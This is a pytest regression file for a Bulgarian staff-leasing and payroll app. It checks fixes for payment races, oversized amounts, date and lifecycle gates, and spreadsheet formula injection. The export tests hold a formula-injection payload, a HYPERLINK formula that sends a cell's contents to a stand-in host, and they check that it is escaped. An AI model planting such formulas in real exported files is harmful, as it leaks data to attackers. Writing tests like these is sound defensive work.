"""Battery wave, group „money“: the leasing money and lifecycle gates the adversarial battery found open.

Each test names its finding. Races are played as a fixed interleaving: the first writer holds its transaction open
while a second connection, in a thread, tries the same step; then the first commits. All data is invented."""
import csv
import io
import threading
import time
import zipfile
from datetime import date, timedelta
from decimal import Decimal

import pytest

from docautomate import lease_calc, lease_db, lease_ops, lease_pay, lease_reserve
from test_lease_ops import assign, grid_form, last_month, ym
from test_lease_pay import month_of_work, rates
from test_lease_portal import db, lapp, portal, reserve, seed, staff  # noqa: F401  (fixtures)
from test_lease_proforma_pay import approved

TODAY = date.today()
D = TODAY.strftime("%d.%m.%Y")


def _conn(app):
    c = db(app)
    c.execute("PRAGMA busy_timeout=10000")
    return c


def _second_writer(app, step, out):
    """Run step(conn) on a second connection in a thread, inside a request context (auth.username)."""
    def go():
        c = _conn(app)
        with app.test_request_context():
            try:
                out["r"] = step(c)
                c.commit()
            except Exception as exc:          # recorded, asserted by the test
                out["r"] = exc
        c.close()
    t = threading.Thread(target=go)
    t.start()
    return t


def _race(app, first_step, second_step):
    """first_step on conn1 (left uncommitted), second_step on conn2 meanwhile; conn1 commits, then conn2 finishes."""
    c1 = _conn(app)
    with app.test_request_context():
        r1 = first_step(c1)
    out = {}
    t = _second_writer(app, second_step, out)
    time.sleep(0.6)                           # the second writer reads (old code) or waits for the lock (fixed)
    c1.commit()
    c1.close()
    t.join(15)
    return r1, out.get("r")


# ---------------------------------------------------------------------------------------- S3-01 payments race

def test_s3_01_two_payments_at_once_cannot_overpay(lapp, staff):
    ns = seed(lapp)
    iid, _a = approved(lapp, staff, ns)                       # 1 032,00 in all
    pay = lambda c, note: lease_pay.add_payment(c, iid, TODAY, "1032,00", note)   # noqa: E731
    r1, r2 = _race(lapp, lambda c: pay(c, "first"), lambda c: pay(c, "second"))
    assert r1 == ""
    assert isinstance(r2, str) and "над останалата сума" in r2, r2
    conn = db(lapp)
    assert [r[0] for r in conn.execute("SELECT amount FROM a3_payment WHERE invoice_id=?", (iid,))] == ["1032.00"]
    conn.close()


# ---------------------------------------------------------------------------------------- S3-06, S3-03 amounts

def test_s3_06_payment_amounts_in_cents_without_exponent(lapp, staff):
    ns = seed(lapp)
    iid, _a = approved(lapp, staff, ns)
    for bad in ("0,001", "1E+1", "1e3"):
        r = staff.post(f"/leasing/invoices/{iid}", data={"action": "pay", "paid_on": D, "amount": bad, "note": ""})
        assert r.status_code == 200 and "Сума: положително число" in r.get_data(as_text=True), bad
    conn = db(lapp)
    assert conn.execute("SELECT count(*) FROM a3_payment").fetchone()[0] == 0
    conn.close()
    assert staff.post(f"/leasing/invoices/{iid}", data={"action": "pay", "paid_on": D, "amount": "10,50",
                                                         "note": ""}).status_code == 302


def test_s3_03_huge_amounts_are_a_calc_error_not_a_crash():
    s = lease_calc.PayrollSettings.build({"regular": "1"}, "0.1378", "0.1892", "0.10")
    with pytest.raises(lease_calc.CalcError):
        lease_calc.payslip({"regular": "24"}, "1E+27", [], s)
    with pytest.raises(lease_calc.CalcError):
        lease_calc.invoice([lease_calc.InvoiceLineIn("w", "p", "regular", "200", "1E+27")], "0.20")
    with pytest.raises(lease_calc.CalcError):
        lease_calc.invoice([lease_calc.InvoiceLineIn("w", "p", "regular", "200", "10")], "0.20", rounding=Decimal(0))
    # the ordinary case is unchanged
    assert lease_calc.invoice([lease_calc.InvoiceLineIn("w", "p", "regular", "8", "10")], "0.20").gross == Decimal("96.00")


def test_s3_03_huge_deduction_is_refused_and_a_stored_one_does_not_break_the_payroll(lapp, staff):
    ns = seed(lapp)
    rates(lapp)
    _aid, first, _last = month_of_work(lapp, ns)
    r = staff.post("/leasing/deductions", data={"what": "deduction", "worker": str(ns.ramesh), "amount": "1E+26",
                                                "kind": "advance", "mode": "once", "from_month": ym(first)})
    assert r.status_code == 200 and "Сума: положително число" in r.get_data(as_text=True)
    conn = db(lapp)
    conn.execute("INSERT INTO a3_deduction (candidate_id, kind, amount, mode, from_month) VALUES (?, 'advance',"
                 " '100000000000000000000000000', 'once', ?)", (ns.ramesh, ym(first)))
    conn.commit()
    conn.close()
    assert staff.get(f"/leasing/payroll?m={ym(first)}").status_code == 200


# ---------------------------------------------------------------------------------------- S3-04, D2-05 exports

FORMULA = '=HYPERLINK("http://x.invalid/?a="&C2,"click")'


def test_s3_04_d2_05_payroll_exports_keep_a_formula_name_as_text(lapp, staff):
    ns = seed(lapp)
    conn = db(lapp)
    conn.execute("UPDATE candidate SET name_lat=? WHERE id=?", (FORMULA, ns.ramesh))
    conn.commit()
    conn.close()
    rates(lapp)
    _aid, first, _last = month_of_work(lapp, ns)
    m = ym(first)
    rows = list(csv.reader(io.StringIO(staff.get(f"/leasing/payroll/export.csv?m={m}").data.decode("utf-8-sig")),
                           delimiter=";"))
    names = [r[1] for r in rows[1:]]
    assert names == ["'" + FORMULA], names
    data = staff.get(f"/leasing/payroll/export.xlsx?m={m}").data
    sheet = zipfile.ZipFile(io.BytesIO(data)).read("xl/worksheets/sheet1.xml").decode("utf-8")
    assert "<f>" not in sheet


def test_d2_05_hours_template_writes_names_as_text(lapp):
    ns = seed(lapp)
    conn = db(lapp)
    conn.execute("UPDATE candidate SET name_lat=? WHERE id=?", (FORMULA, ns.ramesh))
    conn.commit()
    first, last = last_month()
    conn.close()
    assign(lapp, ns.ramesh, ns.a, first, last, ns.eor, title="=1+1")
    conn = db(lapp)
    with lapp.test_request_context():
        data = lease_ops.excel_template(conn, ns.a, ym(first), TODAY)
    conn.close()
    sheet = zipfile.ZipFile(io.BytesIO(data)).read("xl/worksheets/sheet1.xml").decode("utf-8")
    assert "<f>" not in sheet


# ---------------------------------------------------------------------------------------- S3-07, S3-08 invoices

def test_s3_07_due_date_before_issue_date_is_refused(lapp, staff):
    ns = seed(lapp)
    iid, _a = approved(lapp, staff, ns)
    r = staff.post(f"/leasing/invoices/{iid}", data={"action": "issue", "number": "0000000777",
                                                     "issue_date": D, "due_date": "01.01.2020"})
    assert r.status_code == 200 and "преди датата на издаване" in r.get_data(as_text=True)
    conn = db(lapp)
    assert conn.execute("SELECT status FROM a3_invoice WHERE id=?", (iid,)).fetchone()[0] == "approved"
    conn.close()


def test_s3_08_approve_returns_a_calc_error_as_a_refusal(lapp, staff):
    ns = seed(lapp)
    rates(lapp)
    _aid, first, _last = month_of_work(lapp, ns)
    a = portal(lapp, ns.ta)
    a.post("/naem/chasove/potvardi", data={"csrf": a.csrf, "kind": "month", "start": first.isoformat()})
    r = staff.post("/leasing/invoices/new", data={"client": str(ns.a), "m": ym(first)})
    iid = int(r.headers["Location"].rstrip("/").rsplit("/", 1)[1])
    conn = db(lapp)
    conn.execute("UPDATE a3_invoice SET vat_rate='1.5' WHERE id=?", (iid,))   # a stored value that no longer parses
    conn.commit()
    conn.close()
    r = staff.post(f"/leasing/invoices/{iid}", data={"action": "approve"})
    assert r.status_code == 200 and "ДДС" in r.get_data(as_text=True)


# ---------------------------------------------------------------------------------------- extensions (S4-01..03, S4-06)

def _ext_setup(app):
    ns = seed(app)
    aid = assign(app, ns.ramesh, ns.a, TODAY - timedelta(days=10), TODAY + timedelta(days=20), ns.eor)
    return ns, aid


def test_s1_03_s4_03_s10_08_two_extension_requests_at_once_leave_one_pending(lapp):
    ns, aid = _ext_setup(lapp)
    req = lambda c, days: lease_ops.request_extension(   # noqa: E731
        c, aid, ns.a, TODAY + timedelta(days=days), "", TODAY, "тест")
    r1, r2 = _race(lapp, lambda c: req(c, 40), lambda c: req(c, 50))
    assert r1 == "" and r2 == "вече има заявка за удължаване, която чака решение", r2
    conn = db(lapp)
    assert conn.execute("SELECT count(*) FROM a3_extension WHERE status='pending'").fetchone()[0] == 1
    conn.close()


def test_s4_02_approve_and_refuse_at_once_cannot_both_be_recorded(lapp):
    ns, aid = _ext_setup(lapp)
    conn = db(lapp)
    with lapp.test_request_context():
        assert lease_ops.request_extension(conn, aid, ns.a, TODAY + timedelta(days=40), "", TODAY, "тест") == ""
    conn.commit()
    xid = conn.execute("SELECT id FROM a3_extension").fetchone()[0]
    conn.close()
    r1, r2 = _race(lapp, lambda c: lease_ops.decide_extension(c, xid, True, "", TODAY),
                   lambda c: lease_ops.decide_extension(c, xid, False, "не", TODAY))
    assert r1 == "" and r2 == "заявката вече е решена", r2
    conn = db(lapp)
    assert conn.execute("SELECT status FROM a3_extension").fetchone()[0] == "approved"
    assert conn.execute("SELECT end_date FROM a2_assignment WHERE id=?", (aid,)).fetchone()[0] == \
        (TODAY + timedelta(days=40)).isoformat()
    conn.close()


def test_s4_01_extend_checks_the_overlap_under_the_write_lock(lapp, monkeypatch):
    ns, aid = _ext_setup(lapp)
    seen = []
    real = lease_reserve.overlapping

    def spy(conn, *a, **k):
        seen.append(conn.in_transaction)       # a write transaction is already open when the overlap is read
        return real(conn, *a, **k)
    monkeypatch.setattr(lease_reserve, "overlapping", spy)
    conn = db(lapp)
    with lapp.test_request_context():
        assert lease_ops.extend(conn, aid, TODAY + timedelta(days=30), TODAY) == ""
    conn.commit()
    conn.close()
    assert seen == [True]


def test_s4_06_extension_into_a_pending_reservation_is_refused(lapp):
    ns, aid = _ext_setup(lapp)
    conn = db(lapp)
    with lapp.test_request_context():
        created, refused = lease_reserve.reserve(
            conn, employer_id=ns.b, contract_id=ns.cb, link_id=None, worker_ids=[ns.ramesh],
            start=TODAY + timedelta(days=21), n=2, unit="weeks", work_from="", work_to="", note="", today=TODAY,
            who="тест")
        assert created and not refused, refused
        err = lease_ops.extend(conn, aid, TODAY + timedelta(days=40), TODAY)
    conn.rollback()
    assert "резервиран от Ресторант Бета ООД" in err, err
    assert conn.execute("SELECT end_date FROM a2_assignment WHERE id=?", (aid,)).fetchone()[0] == \
        (TODAY + timedelta(days=20)).isoformat()
    conn.close()


# ---------------------------------------------------------------------------------------- reservations (S2-02, S2-04, S4-05, S6-04)

def _confirm_form(ns, start, end):
    return {"employer_of_record_id": str(ns.eor), "position": "Готвач", "site": "Хотел, корпус А",
            "start_date": start.strftime("%d.%m.%Y"), "end_date": end.strftime("%d.%m.%Y"), "work_from": "07:00",
            "work_to": "15:00", "pay_rate": "3,20", "bill_rate": "10,00", "notes": ""}


def _one_reservation(app, ns):
    a = portal(app, ns.tb)
    reserve(a, ns.anil, duration="weeks:1")
    conn = db(app)
    rid = conn.execute("SELECT id FROM a3_reservation").fetchone()[0]
    conn.close()
    return rid


def test_s2_02_reservation_of_a_terminated_contract_is_not_confirmed(lapp, staff):
    ns = seed(lapp)
    rid = _one_reservation(lapp, ns)
    conn = db(lapp)
    conn.execute("UPDATE a3_contract SET status='terminated' WHERE id=?", (ns.cb,))
    conn.commit()
    start = TODAY + timedelta(days=7)
    r = staff.post(f"/leasing/reservations/{rid}", data=_confirm_form(ns, start, start + timedelta(days=6)))
    assert r.status_code == 200 and "вече не е подписан" in r.get_data(as_text=True)
    assert conn.execute("SELECT status FROM a3_reservation").fetchone()[0] == "pending"
    assert conn.execute("SELECT count(*) FROM a2_assignment").fetchone()[0] == 0
    conn.close()


def test_s2_04_s4_05_confirm_does_not_start_before_the_reserved_period(lapp, staff):
    ns = seed(lapp)
    rid = _one_reservation(lapp, ns)
    r = staff.post(f"/leasing/reservations/{rid}",
                   data=_confirm_form(ns, TODAY - timedelta(days=400), TODAY + timedelta(days=900)))
    assert r.status_code == 200 and "преди резервирания период" in r.get_data(as_text=True)
    conn = db(lapp)
    assert conn.execute("SELECT count(*) FROM a2_assignment").fetchone()[0] == 0
    conn.close()


def test_s4_05_an_inactive_worker_is_not_confirmed(lapp, staff):
    ns = seed(lapp)
    rid = _one_reservation(lapp, ns)
    conn = db(lapp)
    conn.execute("UPDATE a3_worker SET inactive=1 WHERE candidate_id=?", (ns.anil,))
    conn.commit()
    start = TODAY + timedelta(days=7)
    r = staff.post(f"/leasing/reservations/{rid}", data=_confirm_form(ns, start, start + timedelta(days=6)))
    assert r.status_code == 200 and "неактивен" in r.get_data(as_text=True)
    assert conn.execute("SELECT count(*) FROM a2_assignment").fetchone()[0] == 0
    conn.close()


def test_s6_04_preliminary_reservation_does_not_start_before_arrival(lapp):
    ns = seed(lapp)
    a = portal(lapp, ns.ta)
    reserve(a, ns.mohammed, start=(TODAY + timedelta(days=1)).isoformat(), duration="weeks:1")
    conn = db(lapp)
    assert conn.execute("SELECT count(*) FROM a3_reservation").fetchone()[0] == 0
    conn.close()
    reserve(a, ns.mohammed, start=(TODAY + timedelta(days=40)).isoformat(), duration="weeks:1")
    conn = db(lapp)
    assert conn.execute("SELECT count(*) FROM a3_reservation").fetchone()[0] == 1
    conn.close()


# ---------------------------------------------------------------------------------------- contracts and links (S2-03, S2-05, S2-06)

def _contract_form(**over):
    return {"number": "Д-А1", "status": "signed", "signed_date": "01.12.2026", "payment_term_days": "15", "notes": "",
            "rate_position": "Готвач", "rate_type": "", "rate_value": "10,00", **over}


@pytest.mark.parametrize("term", ["²", "9" * 30])
def test_s2_05_payment_term_odd_digits_is_a_form_error(lapp, staff, term):
    ns = seed(lapp)
    r = staff.post(f"/leasing/contracts/{ns.ca}", data=_contract_form(payment_term_days=term))
    assert r.status_code == 200 and "Срок на плащане: цял брой дни" in r.get_data(as_text=True)


def test_s2_03_terminating_ends_the_links_and_re_signing_does_not_revive_them(lapp, staff):
    ns = seed(lapp)
    c = portal(lapp, ns.ta)
    assert c.get("/naem/").status_code == 200
    assert staff.post(f"/leasing/contracts/{ns.ca}", data=_contract_form(status="terminated")).status_code == 302
    conn = db(lapp)
    assert conn.execute("SELECT active FROM a3_link WHERE id=?", (ns.la,)).fetchone()[0] == 0
    assert conn.execute("SELECT count(*) FROM a3_portal_session WHERE link_id=?", (ns.la,)).fetchone()[0] == 0
    conn.close()
    assert staff.post(f"/leasing/contracts/{ns.ca}", data=_contract_form(status="signed")).status_code == 302
    assert c.get("/naem/").status_code != 200
    assert lapp.test_client().get(f"/naem/l/{ns.ta}").status_code != 302


def test_s2_06_a_preview_stopped_by_signing_stays_stopped(lapp, staff):
    ns = seed(lapp)
    conn = db(lapp)
    conn.execute("UPDATE a3_contract SET status='draft', signed_date=NULL WHERE id=?", (ns.ca,))
    conn.commit()
    staff.post(f"/leasing/contracts/{ns.ca}/link", data={"kind": "preview"})
    plid = conn.execute("SELECT link_id FROM a3_link_preview").fetchone()[0]
    assert staff.post(f"/leasing/contracts/{ns.ca}", data=_contract_form(status="signed")).status_code == 302
    assert conn.execute("SELECT active FROM a3_link WHERE id=?", (plid,)).fetchone()[0] == 0
    assert staff.post(f"/leasing/contracts/{ns.ca}",
                      data=_contract_form(status="draft", signed_date="")).status_code == 302
    staff.post(f"/leasing/links/{plid}/resume")
    staff.post(f"/leasing/links/{plid}/renew")
    assert conn.execute("SELECT active FROM a3_link WHERE id=?", (plid,)).fetchone()[0] == 0
    conn.close()


# ---------------------------------------------------------------------------------------- settings (S4-04)

def test_s4_04_hold_days_are_bounded_on_save_and_on_read(lapp, staff):
    from test_lease_portal import settings_form
    seed(lapp)
    r = staff.post("/leasing/settings", data=settings_form(hold_working_days="99999999"))
    assert r.status_code == 200 and "от 0 до 30" in r.get_data(as_text=True)
    r = staff.post("/leasing/settings", data=settings_form(hold_working_days="²"))
    assert r.status_code == 200 and "цяло число" in r.get_data(as_text=True)
    conn = db(lapp)
    conn.execute("INSERT INTO a3_setting (key, value) VALUES ('hold_working_days', '99999999')"
                 " ON CONFLICT(key) DO UPDATE SET value=excluded.value")
    conn.commit()
    assert lease_db.int_setting(conn, "hold_working_days") == 30   # a value stored before the bound is read inside it
    conn.close()


# ---------------------------------------------------------------------------------------- hours (S1-04, S10-07)

def test_s1_04_employer_cannot_record_hours_for_days_to_come(lapp):
    ns = seed(lapp)
    aid = assign(lapp, ns.ramesh, ns.a, TODAY - timedelta(days=5), TODAY + timedelta(days=60), ns.eor)
    p = portal(lapp, ns.ta)
    future = TODAY + timedelta(days=20)
    r = p.post(f"/naem/chasove/{aid}?m={ym(future)}", data=grid_form(p, future, regular="8"))
    assert r.status_code == 200 and "денят още не е дошъл" in r.get_data(as_text=True)
    conn = db(lapp)
    assert conn.execute("SELECT count(*) FROM a3_hours").fetchone()[0] == 0
    conn.close()
    assert p.post(f"/naem/chasove/{aid}?m={ym(TODAY)}", data=grid_form(p, TODAY, regular="8")).status_code == 302


def test_s10_07_the_same_dispute_twice_is_recorded_and_mailed_once(lapp):
    ns = seed(lapp)
    first, _last = last_month()
    conn = db(lapp)
    with lapp.test_request_context():
        assert lease_ops.dispute_period(conn, ns.a, "month", first, "липсват 8 часа", "тест") == ""
        assert lease_ops.dispute_period(conn, ns.a, "month", first, "липсват 8 часа", "тест") != ""
        assert lease_ops.dispute_period(conn, ns.a, "month", first, "липсват и 4 часа", "тест") == ""
    conn.commit()
    conn.close()
